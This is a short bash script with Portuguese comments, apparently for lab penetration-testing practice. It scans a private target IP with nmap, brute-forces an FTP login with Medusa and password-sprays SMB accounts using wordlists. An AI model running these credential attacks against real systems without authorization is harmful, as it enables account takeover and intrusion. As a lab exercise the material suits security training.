#!/bin/bash
# Script de exemplo para executar os testes básicos (apenas em lab)
TARGET_IP="192.168.56.101"
FTP_USER="ftpuser"
SMB_USERS_FILE="wordlists/smb_users.txt"
SMB_PASSLIST="wordlists/common-100.txt"

mkdir -p results

echo "==> Nmap: enumeração completa"
nmap -sV -p- $TARGET_IP -oN results/nmap_full_scan_$(date +%F_%T).txt

echo "==> Teste FTP com Medusa"
medusa -h $TARGET_IP -u $FTP_USER -P wordlists/common-100.txt -M ftp -f

echo "==> Password spraying SMB (Medusa)"
medusa -h $TARGET_IP -U $SMB_USERS_FILE -P $SMB_PASSLIST -M smb

# Nota: para formulários web, use Hydra ou scripts customizados.
